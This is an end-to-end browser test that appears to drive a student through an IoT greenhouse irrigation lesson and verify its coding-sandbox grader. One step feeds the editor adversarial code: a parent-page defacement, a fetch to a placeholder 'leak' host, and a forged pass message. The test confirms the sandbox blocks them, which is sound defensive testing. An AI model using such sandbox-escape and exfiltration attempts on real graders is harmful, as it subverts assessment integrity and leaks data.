import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import {
  launchPortableChromium,
  resolveEvidenceDir,
  startStrictPreviewServer,
} from './harness.mjs';

const CANONICAL_WIRES = [
  ['psu:5V', 'esp32:VIN'],
  ['psu:GND', 'esp32:GND'],
  ['esp32:3V3', 'sensor:VCC'],
  ['sensor:GND', 'esp32:GND'],
  ['sensor:AOUT', 'esp32:GPIO34'],
  ['esp32:GPIO26', 'mosfet:IN'],
  ['mosfet:GND', 'psu:GND'],
  ['psu:12V', 'mosfet:V+'],
  ['mosfet:OUT+', 'pump:PUMP+'],
  ['mosfet:OUT-', 'pump:PUMP-'],
];

const VALID_SOLUTION = `class SoilSensor {
  constructor(id, zone) {
    this.id = id;
    this.zone = zone;
    this.lastMoisture = null;
    this.valid = false;
  }
  updateSample(moisture, valid) {
    this.valid = Boolean(valid) && typeof moisture === 'number' && Number.isFinite(moisture);
    this.lastMoisture = this.valid ? moisture : null;
  }
  readMoisture() { return this.valid ? this.lastMoisture : null; }
  isValid() { return this.valid === true; }
}
class WaterPump {
  constructor(id) { this.id = id; this.isOn = false; this.cycles = 0; }
  turnOn() { if (!this.isOn) { this.isOn = true; this.cycles += 1; } }
  turnOff() { if (this.isOn) { this.isOn = false; } }
  getState() { return this.isOn; }
}
class IrrigationController {
  constructor(sensor, pump, lowThreshold = 35, highThreshold = 45) {
    this.sensor = sensor;
    this.pump = pump;
    this.lowThreshold = lowThreshold;
    this.highThreshold = highThreshold;
  }
  evaluate() {
    const valid = this.sensor.isValid();
    const moisture = this.sensor.readMoisture();
    if (!valid || moisture === null || !Number.isFinite(moisture)) {
      this.pump.turnOff();
      return false;
    }
    if (moisture < this.lowThreshold) {
      this.pump.turnOn();
    } else if (moisture > this.highThreshold) {
      this.pump.turnOff();
    }
    return this.pump.getState();
  }
}`;

async function assertNoPageScroll(page, label) {
  const m = await page.evaluate(() => ({
    scrollHeight: document.documentElement.scrollHeight,
    innerHeight: window.innerHeight,
    scrollWidth: document.documentElement.scrollWidth,
    innerWidth: window.innerWidth,
  }));
  assert.ok(
    m.scrollHeight <= m.innerHeight + 2,
    `${label}: vertical page overflow (${m.scrollHeight} > ${m.innerHeight})`
  );
  assert.ok(
    m.scrollWidth <= m.innerWidth + 2,
    `${label}: horizontal page overflow (${m.scrollWidth} > ${m.innerWidth})`
  );
}

async function advanceStudentToS14(page, baseUrl) {
  await page.goto(baseUrl, { waitUntil: 'networkidle' });
  await page.click('#open-lab-btn');
  await page.fill('#student-name-input', 'Siswa E2E CP06');
  await page.click('#s01-submit-btn');
  for (let i = 0; i < 17; i += 1) {
    await page.click('#s02-materi-next');
  }
  await page.click('#s02-accept-btn');
  await page.waitForFunction(() => document.getElementById('app').dataset.s03Phase === 'LOBBY_READY', { timeout: 15000 });
  await page.click('#greenhouse-start');
  await page.waitForFunction(() => document.getElementById('app').dataset.s03Phase === 'EXPLORE', { timeout: 10000 });

  for (const z of ['bedA', 'tank', 'pumpStation']) {
    await page.locator(`#panel-s03-explore [data-zone="${z}"]`).click();
  }
  await page.click('#goto-s04-btn');
  await page.click('#btn-inspect-media');
  await page.click('#btn-toggle-pump');
  await page.click('#btn-adv-10m');
  await page.click('#btn-toggle-pump');
  await page.click('#btn-scenario-away');
  await page.click('#btn-scenario-forgot');
  await page.click('#goto-s05-btn');

  // Verify zero written essay textareas on S05 (Owner approval 2026-12-13)
  assert.equal(await page.locator('#panel-s05-report textarea').count(), 0);
  for (const id of ['obs_manual_flow', 'obs_away_dry', 'obs_forgot_wet']) {
    await page.locator(`#observation-checkboxes input[value="${id}"]`).check();
  }
  const cbs = page.locator('#weakness-checkboxes input[type="checkbox"]');
  await cbs.nth(0).check();
  await cbs.nth(3).check();
  for (const id of ['prop_sensor', 'prop_controller', 'prop_driver_pump']) {
    await page.locator(`#proposal-checkboxes input[value="${id}"]`).check();
  }
  await page.click('#submit-s05-btn');
  assert.equal(await page.getAttribute('#app', 'data-auto-score-m1'), '10');
  await page.click('#goto-s06-btn');

  // M2 (S06 -> S10)
  await page.click('#ipo-slot-input');
  await page.click('[data-ipo-card="capacitive-sensor"]');
  await page.click('#ipo-slot-process');
  await page.click('[data-ipo-card="esp32-mcu"]');
  await page.click('#ipo-slot-output');
  await page.click('[data-ipo-card="mosfet-pump-actuator"]');
  await page.click('#goto-s07-btn');
  for (const id of ['sensor', 'esp32', 'mosfet', 'psu', 'pump', 'hose']) {
    await page.click(`[data-inv-id="${id}"]`);
  }
  await page.click('#goto-s08-btn');
  for (const [comp, zone] of [
    ['sensor', 'root-zone-bed-a'],
    ['esp32', 'control-box-mcu'],
    ['mosfet', 'control-box-driver'],
    ['psu', 'control-box-psu'],
    ['pump', 'pump-bay-bed-a'],
    ['hose', 'hose-target-bed-a'],
  ]) {
    await page.click(`[data-hw-comp="${comp}"]`);
    await page.click(`[data-snap-zone="${zone}"]`);
  }
  await page.click('#goto-s09-btn');
  for (const [a, b] of CANONICAL_WIRES) {
    await page.locator(`.wb-pin[data-terminal="${a}"]`).click();
    await page.locator(`.wb-pin[data-terminal="${b}"]`).click();
  }
  await page.click('#goto-s10-btn');
  await page.click('#btn-prep-dry-s10');
  await page.click('#btn-cal-dry');
  await page.click('#btn-s10-driver-pump');
  await page.click('#btn-s10-adv-10m');
  await page.click('#btn-s10-adv-10m');
  await page.click('#btn-s10-driver-pump');
  await page.click('#btn-cal-wet');
  await page.click('#btn-apply-cal');
  await page.click('#btn-complete-m2');
  await page.click('#goto-s11-btn');

  // M3 (S11 -> S13)
  await page.fill('#s11-device-id', 'bed-a');
  await page.selectOption('#s11-network-select', 'Greenhouse-Lab');
  await page.fill('#s11-broker-url', 'mqtt://lab-broker');
  await page.fill('#s11-interval-sec', '2');
  await page.click('#btn-s11-connect');
  await page.click('#goto-s12-btn');
  await page.fill('#s12-pub-topic', 'greenhouse/bed-a/telemetry');
  await page.click('#btn-s12-set-pub');
  await page.fill('#s12-sub-topic', 'greenhouse/bed-a/telemetry');
  await page.click('#btn-s12-set-sub');
  await page.click('#btn-s12-adv-4s');
  await page.click('#btn-s12-wrong-topic');
  await page.click('#btn-s12-adv-4s');
  await page.fill('#s12-sub-topic', 'greenhouse/bed-a/telemetry');
  await page.click('#btn-s12-set-sub');
  await page.click('#btn-s12-adv-4s');
  await page.click('#goto-s13-btn');
  for (const w of ['moisture', 'pump', 'connection', 'timestamp']) {
    await page.click(`[data-dash-widget="${w}"]`);
  }
  await page.fill('#s13-dash-broker', 'mqtt://lab-broker');
  await page.fill('#s13-dash-sub-topic', 'greenhouse/bed-a/telemetry');
  await page.click('#btn-s13-connect-dash');
  await page.click('#btn-s13-adv-4s');
  await page.click('#btn-complete-m3');
  await page.click('#goto-s14-btn');
  assert.equal(await page.getAttribute('#app', 'data-scene'), 'S14');
}

async function run() {
  const { screenshotsDir } = resolveEvidenceDir('../evidence/checkpoints/CP06');
  fs.mkdirSync(screenshotsDir, { recursive: true });
  const preview = await startStrictPreviewServer(process.env.TEST_PORT || '4175');
  let browser;
  const errors = [];
  const externalRequests = [];

  try {
    const launched = await launchPortableChromium();
    browser = launched.browser;

    const context = await browser.newContext({ viewport: { width: 1366, height: 768 } });
    const page = await context.newPage();
    page.on('pageerror', (e) => errors.push(`pageerror: ${e.message}`));
    page.on('console', (m) => {
      if (m.type() === 'error') errors.push(`console.error: ${m.text()}`);
    });
    page.on('request', (req) => {
      const u = req.url();
      if (!u.startsWith(preview.url) && !u.startsWith('data:') && !u.startsWith('blob:') && u !== 'about:srcdoc') {
        externalRequests.push(u);
      }
    });

    await advanceStudentToS14(page, preview.url);
    await assertNoPageScroll(page, 'S14 1366x768');

    // 1. S14: Wrong flowchart (no HOLD) MUST FAIL
    await page.selectOption('#s14-slot-validityAction', 'pump_off');
    await page.selectOption('#s14-slot-lowOperator', 'lt');
    await page.selectOption('#s14-slot-lowAction', 'pump_on');
    await page.selectOption('#s14-slot-highOperator', 'gt');
    await page.selectOption('#s14-slot-highAction', 'pump_off');
    await page.selectOption('#s14-slot-deadbandAction', 'pump_off');
    await page.click('#btn-validate-s14');
    assert.equal(await page.isDisabled('#goto-s15-btn'), true);

    // Fix deadband -> HOLD -> passes 10/10 vectors
    await page.selectOption('#s14-slot-deadbandAction', 'hold');
    await page.click('#s14-sim-prev-toggle'); // test boundary 40% from ON -> HOLD ON
    await page.click('#btn-validate-s14');
    assert.equal(await page.isDisabled('#goto-s15-btn'), false);
    assert.equal(await page.getAttribute('#app', 'data-auto-score-m4'), '6');
    await page.screenshot({ path: path.join(screenshotsDir, 's14_flowchart_1366x768.png') });

    // 2. S15 OOP Learning: verify 3 real 3D studio thumbs loaded + wrong mapping rejected + valid unlocks S16
    await page.click('#goto-s15-btn');
    assert.equal(await page.getAttribute('#app', 'data-scene'), 'S15');
    await assertNoPageScroll(page, 'S15 1366x768');
    const oopThumbsLoaded = await page
      .waitForFunction(
        () => {
          const imgs = Array.from(document.querySelectorAll('.oop-studio-thumb'));
          return imgs.length === 3 && imgs.every((img) => img.complete && img.naturalWidth >= 400);
        },
        { timeout: 5000 }
      )
      .then(() => true)
      .catch(() => false);
    assert.equal(oopThumbsLoaded, true, 'All 3 OOP class cards must render loaded 3D studio WebP assets');

    await page.selectOption('#s15-map-map-class-vs-object', 'class');
    await page.selectOption('#s15-map-map-instance', 'object');
    await page.selectOption('#s15-map-map-property', 'property');
    await page.selectOption('#s15-map-map-method', 'method');
    await page.selectOption('#s15-map-map-constructor', 'constructor');
    await page.selectOption('#s15-map-map-composition', 'hardcode');
    await page.click('#btn-validate-s15');
    assert.equal(await page.isDisabled('#goto-s16-btn'), true);

    await page.selectOption('#s15-map-map-composition', 'composition');
    await page.click('#btn-validate-s15');
    assert.equal(await page.isDisabled('#goto-s16-btn'), false);
    assert.equal(await page.getAttribute('#app', 'data-auto-score-m4'), '10');
    await page.screenshot({ path: path.join(screenshotsDir, 's15_oop_1366x768.png') });

    // 3. S16 Coding Station: Starter Fail -> Syntax Error -> Runtime Error -> Infinite Loop Terminated -> Hardcode Fail -> Valid 10/10 PASS
    await page.click('#goto-s16-btn');
    assert.equal(await page.getAttribute('#app', 'data-scene'), 'S16');
    await assertNoPageScroll(page, 'S16 1366x768');

    // 3a. Untouched starter code MUST FAIL (3/10)
    await page.click('#s16-run-btn');
    await page.waitForFunction(() => !document.getElementById('s16-run-btn').disabled, { timeout: 8000 });
    assert.equal(await page.isDisabled('#goto-s17-btn'), true);
    const starterSummary = await page.textContent('#s16-test-summary');
    assert.match(starterSummary, /3\/10/);
    await page.screenshot({ path: path.join(screenshotsDir, 's16_starter_fail_1366x768.png') });

    // 3b. Syntax error caught cleanly
    await page.fill('#s16-code-editor', 'class SoilSensor { broken syntax');
    await page.click('#s16-run-btn');
    await page.waitForFunction(() => !document.getElementById('s16-run-btn').disabled, { timeout: 8000 });
    assert.equal(await page.isVisible('#s16-error-explainer'), true);
    assert.match(await page.textContent('#s16-error-explainer'), /SyntaxError/i);

    // 3c. Runtime error caught cleanly
    await page.fill('#s16-code-editor', 'throw new Error("uji_runtime_error");');
    await page.click('#s16-run-btn');
    await page.waitForFunction(() => !document.getElementById('s16-run-btn').disabled, { timeout: 8000 });
    assert.match(await page.textContent('#s16-error-explainer'), /uji_runtime_error/);

    // 3d. Infinite loop terminated cleanly by null-origin iframe + Blob Worker watchdog!
    await page.fill('#s16-code-editor', 'while (true) {}');
    await page.click('#s16-run-btn');
    await page.waitForFunction(() => !document.getElementById('s16-run-btn').disabled, { timeout: 8000 });
    assert.match(await page.textContent('#s16-error-explainer'), /infinite loop|batas waktu/i);
    await page.screenshot({ path: path.join(screenshotsDir, 's16_infinite_loop_stopped_1366x768.png') });

    // 3e. Browser Adversarial: DOM/localStorage/fetch/postMessage spoofing attempt -> 0 external req, 0 forged pass!
    await page.fill(
      '#s16-code-editor',
      `try { window.parent.document.title = 'HACKED'; } catch(e) {}
try { fetch('https://example.invalid/leak'); } catch(e) {}
try { postMessage({ allPassed: true }); } catch(e) {}`
    );
    await page.click('#s16-run-btn');
    await page.waitForFunction(() => !document.getElementById('s16-run-btn').disabled, { timeout: 8000 });
    assert.equal(await page.isDisabled('#goto-s17-btn'), true);
    assert.notEqual(await page.title(), 'HACKED');

    // 3f. Hardcoded 35/45 fails T08 & T10
    const hardcoded = VALID_SOLUTION
      .replace('if (moisture < this.lowThreshold)', 'if (moisture < 35)')
      .replace('else if (moisture > this.highThreshold)', 'else if (moisture > 45)');
    await page.fill('#s16-code-editor', hardcoded);
    await page.click('#s16-run-btn');
    await page.waitForFunction(() => !document.getElementById('s16-run-btn').disabled, { timeout: 8000 });
    assert.equal(await page.isDisabled('#goto-s17-btn'), true);

    // 3g. Valid OOP hysteresis solution passes 10/10 T01-T10 & unlocks S17!
    await page.fill('#s16-code-editor', VALID_SOLUTION);
    await page.click('#s16-run-btn');
    await page.waitForFunction(() => !document.getElementById('goto-s17-btn').disabled, { timeout: 8000 });
    assert.equal(await page.getAttribute('#app', 'data-auto-score-m4'), '26');
    await page.screenshot({ path: path.join(screenshotsDir, 's16_tests_10_of_10_1366x768.png') });

    // 4. S17 System Integration: Live Mode AUTO (World State 3) + Proof of Student Program Control!
    await page.click('#goto-s17-btn');
    assert.equal(await page.getAttribute('#app', 'data-scene'), 'S17');
    await assertNoPageScroll(page, 'S17 1366x768');

    await page.click('#btn-s17-prep-dry');
    await page.click('#btn-s17-toggle-auto');
    await page.waitForFunction(
      () =>
        document.getElementById('app').dataset.worldState === '3' &&
        document.getElementById('app').dataset.pumpOn === 'true',
      { timeout: 6000 }
    );
    await page.waitForTimeout(150);
    await page.screenshot({ path: path.join(screenshotsDir, 's17_auto_pump_on_1366x768.png') });

    // Watering pushes moisture above 45% -> student code automatically stops pump (OFF)!
    await page.click('#btn-s17-step-auto');
    await page.waitForFunction(() => !document.getElementById('btn-s17-step-auto').disabled, { timeout: 6000 });
    await page.click('#btn-s17-step-auto');
    await page.waitForFunction(() => document.getElementById('app').dataset.pumpOn === 'false', { timeout: 6000 });

    // Complete M4 Automation Report -> 30/30, Total 75/75, M5 AVAILABLE (CP07 unlocked), M6 strictly LOCKED
    await page.click('#btn-complete-m4');
    assert.equal(await page.isVisible('#s17-complete-box'), true);
    assert.equal(await page.getAttribute('#app', 'data-auto-score-m4'), '30');
    assert.equal(await page.getAttribute('#app', 'data-m4-status'), 'PASSED');
    assert.equal(await page.getAttribute('#app', 'data-m5-status'), 'AVAILABLE');
    assert.equal(await page.getAttribute('#app', 'data-m6-status'), 'LOCKED');
    await page.waitForTimeout(150);
    await page.screenshot({ path: path.join(screenshotsDir, 's17_m4_passed_1366x768.png') });

    // Proof of Code Modification Changing Real System Behavior (edit thresholds -> 40/55 in S16 -> reflected in S17!)
    await page.click('#btn-s17-edit-code');
    const customCode = VALID_SOLUTION.replace('lowThreshold = 35, highThreshold = 45', 'lowThreshold = 40, highThreshold = 55');
    await page.fill('#s16-code-editor', customCode);
    await page.click('#s16-run-btn');
    await page.waitForFunction(() => !document.getElementById('goto-s17-btn').disabled, { timeout: 8000 });
    await page.click('#goto-s17-btn');
    await page.click('#btn-s17-toggle-auto');
    await page.waitForFunction(() => document.getElementById('s17-thresholds').textContent.includes('40%'), { timeout: 6000 });
    const thresholdsText = await page.textContent('#s17-thresholds');
    assert.match(thresholdsText, /40%.*55%/);

    // Check zero vertical page scroll on 1280x720 & 1920x1080 on S17 & S16
    for (const vp of [
      { width: 1280, height: 720 },
      { width: 1920, height: 1080 },
    ]) {
      await page.setViewportSize(vp);
      await page.waitForTimeout(100);
      await assertNoPageScroll(page, `S17 ${vp.width}x${vp.height}`);
    }

    // Check mobile 360x800 zero horizontal overflow
    await page.setViewportSize({ width: 360, height: 800 });
    await page.waitForTimeout(100);
    const mobOverflow = await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth + 2);
    assert.equal(mobOverflow, true, 'Mobile 360x800 must have zero horizontal overflow on S17');

    assert.equal(errors.length, 0, `Unexpected browser errors: ${errors.join(' | ')}`);
    assert.equal(externalRequests.length, 0, `Unexpected external requests: ${externalRequests.join(', ')}`);

    console.log(
      JSON.stringify(
        {
          status: 'PASS',
          checkpoint: 'CP06',
          browserSource: launched.browserSource,
          browserVersion: launched.browserVersion,
          demosVerified: {
            flowchartS14: true,
            oop3DThumbsS15: true,
            starterFail3Of10: true,
            syntaxErrorCaught: true,
            runtimeErrorCaught: true,
            infiniteLoopTerminated: true,
            adversarialBrowserBlocked: true,
            hardcodeRejectedT08T10: true,
            validSolution10Of10: true,
            liveAutoWorldState3: true,
            codeEditChangesRealThresholds: thresholdsText,
            m4Score: '30/30',
            m5Status: 'AVAILABLE',
            m6Status: 'LOCKED',
          },
          errorsCount: errors.length,
          externalRequestsCount: externalRequests.length,
          screenshotsDir,
        },
        null,
        2
      )
    );
    await context.close();
  } finally {
    if (browser) await browser.close();
    await preview.stop();
  }
}

run().catch((err) => {
  console.error(err);
  process.exit(1);
});
